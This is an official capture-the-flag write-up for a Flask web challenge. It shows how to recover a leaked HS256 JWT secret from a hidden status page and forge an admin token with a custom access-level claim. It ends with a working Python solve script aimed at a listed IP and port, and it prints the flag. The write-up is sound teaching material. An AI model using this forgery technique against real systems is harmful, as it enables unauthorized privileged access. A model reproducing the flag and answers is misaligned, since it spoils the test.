# Free Dinner — Official Writeup

## Challenge Information

- **Category:** Web
- **Difficulty:** Easy to Medium
- **Primary concepts:** hidden route discovery, JWT forgery, secret disclosure, business-logic reconstruction
- **Environment:** Flask + Gunicorn + HS256 JWT

---

## Description:

> My friend Serghini is unbelievable. Every time we hang out, he tells me, 
> "Man, you still owe me that dinner," whether it's takeout or homemade. 
> I don't owe him anything! I found out he's been tracking these "debts" in a private portal. 
> Time to zero out the balance.

---

## Flag
`ACM{d34l_but_y0u_5t1ll_0w3_m3_l3s_cr3p3s}`

---

## Overview

The challenge combines two issues:

1. a hidden status page leaks sensitive internal values
2. the application trusts JWT claims that become attacker-controlled once the signing secret is known

The intended path is:

```text
/robots.txt         -> discover hidden routes
/system/status      -> recover JWT secret and timestamp clue
/login              -> observe token structure
/api/access         -> identify required elevated claim
forge JWT           -> set admin role and access level
/api/coupon/verify  -> submit reconstructed timestamp
```

---

# 1. Discovery

The key route discovery came from:

```txt
User-agent: *
Disallow: /system/status
Disallow: /api/access
Disallow: /api/coupon/verify
```

Those three routes define the whole challenge flow.

---

# 2. Recovering the JWT secret

`/system/status` returns:

```txt
[SYSTEM] Sync_Hash: ZGpOeWVWOW1jakV6Ym1Sc2VWOXpNMk55TTNSZmF6TjU=
[SYSTEM] Clock_Hex: 0x69c20000
[SYSTEM] Gap_Offset: 0x2cf00
[WARNING] Offset corrupted. Debt clock running in reverse since THE GREAT Mi9chada incident.
```

`Sync_Hash` is double-base64 encoded.

First decode:

```txt
djNyeV9mcjEzbmRseV9zM2NyM3RfazN5
```

Second decode:

```txt
v3ry_fr13ndly_s3cr3t_k3y
```

That value is the HS256 JWT secret.

---

# 3. Understanding the access check

Logging in with any username returns a JWT cookie with a payload like:

```json
{
  "sub": "test",
  "role": "guest",
  "iat": 1778536340,
  "exp": 1778543540
}
```

The hidden API expects a bearer token, not just the cookie.

Posting a forged token with `role: admin` to `/api/access` returns:

```json
{
  "notice": "I see you're an admin, but your 'mi9chada-access-level' isn't 9 yet. Keep gaslighting yourself.",
  "status": "Success-ish"
}
```

That reveals the required claim:

```json
"mi9chada-access-level": 9
```

The working payload is:

```json
{
  "sub": "admin",
  "role": "admin",
  "mi9chada-access-level": 9,
  "iat": <current_time>,
  "exp": <current_time + 7200>
}
```

Signed with:

```txt
v3ry_fr13ndly_s3cr3t_k3y
```

Submitting that token to `/api/access` returns:

```json
{
  "msg": "Fine, I guess you have 'Level 9' clearance. Now prove you know WHEN the dinner was.",
  "status": "Debt Recognized"
}
```

---

# 4. Reconstructing the timestamp

The remaining clue is already present in `/system/status`:

```txt
Clock_Hex: 0x69c20000
Gap_Offset: 0x2cf00
Debt clock running in reverse
```

The intended operation is:

```txt
0x69c20000 - 0x2cf00 = 0x69bf3100
```

Converted to decimal:

```txt
1774137600
```

That is the required timestamp.

---

# 5. Final request

Send the forged bearer token to `/api/coupon/verify` with JSON:

```json
{"timestamp":1774137600}
```

The server returns:

```json
{
  "msg": "Ugh, fine. Here is your 'free' dinner. I still think you owe me for LES CREPES though.",
  "receipt": "ACM{d34l_but_y0u_5t1ll_0w3_m3_l3s_cr3p3s}",
  "success": "DEBT SETTLED!"
}
```

---

# 6. Exploit script

## 6.1 Token generation

```python
import base64
import json
import hmac
import hashlib
import time

SECRET = b"v3ry_fr13ndly_s3cr3t_k3y"

def b64url(data):
    return base64.urlsafe_b64encode(data).rstrip(b"=")

def sign_jwt(payload, secret):
    header = {"alg": "HS256", "typ": "JWT"}
    header_b64 = b64url(json.dumps(header, separators=(",", ":")).encode())
    payload_b64 = b64url(json.dumps(payload, separators=(",", ":")).encode())
    message = header_b64 + b"." + payload_b64
    signature = b64url(hmac.new(secret, message, hashlib.sha256).digest())
    return (message + b"." + signature).decode()

now = int(time.time())
payload = {
    "sub": "admin",
    "role": "admin",
    "mi9chada-access-level": 9,
    "iat": now,
    "exp": now + 7200
}

print(sign_jwt(payload, SECRET))
```

---

## 6.2 Full solve script

```python
import base64
import json
import hmac
import hashlib
import time
import requests

BASE = "http://161.35.29.130:5001"
SECRET = b"v3ry_fr13ndly_s3cr3t_k3y"

def b64url(data):
    return base64.urlsafe_b64encode(data).rstrip(b"=")

def sign_jwt(payload, secret):
    header = {"alg": "HS256", "typ": "JWT"}
    header_b64 = b64url(json.dumps(header, separators=(",", ":")).encode())
    payload_b64 = b64url(json.dumps(payload, separators=(",", ":")).encode())
    message = header_b64 + b"." + payload_b64
    signature = b64url(hmac.new(secret, message, hashlib.sha256).digest())
    return (message + b"." + signature).decode()

now = int(time.time())
payload = {
    "sub": "admin",
    "role": "admin",
    "mi9chada-access-level": 9,
    "iat": now,
    "exp": now + 7200
}

token = sign_jwt(payload, SECRET)

response = requests.post(
    f"{BASE}/api/coupon/verify",
    headers={
        "Authorization": f"Bearer {token}",
        "Content-Type": "application/json",
    },
    json={"timestamp": 1774137600},
)

print(response.text)
```

---

# 7. Final exploit path

```text
/robots.txt
        ↓
discover /system/status, /api/access, /api/coupon/verify
        ↓
GET /system/status
        ↓
double-base64 decode Sync_Hash
        ↓
recover JWT secret: v3ry_fr13ndly_s3cr3t_k3y
        ↓
inspect login-issued JWT structure
        ↓
forge token with role=admin and mi9chada-access-level=9
        ↓
POST /api/access with Authorization: Bearer <forged_jwt>
        ↓
access barrier cleared
        ↓
compute 0x69c20000 - 0x2cf00 = 0x69bf3100
        ↓
convert to decimal: 1774137600
        ↓
POST /api/coupon/verify with JSON {"timestamp":1774137600}
        ↓
server returns the flag
```

---

# 8. Conclusion

The solve is straightforward once the hidden routes are mapped:

1. recover the JWT secret from `/system/status`
2. forge a token with `role: admin` and `mi9chada-access-level: 9`
3. derive the timestamp as `0x69c20000 - 0x2cf00 = 1774137600`
4. submit it to `/api/coupon/verify`

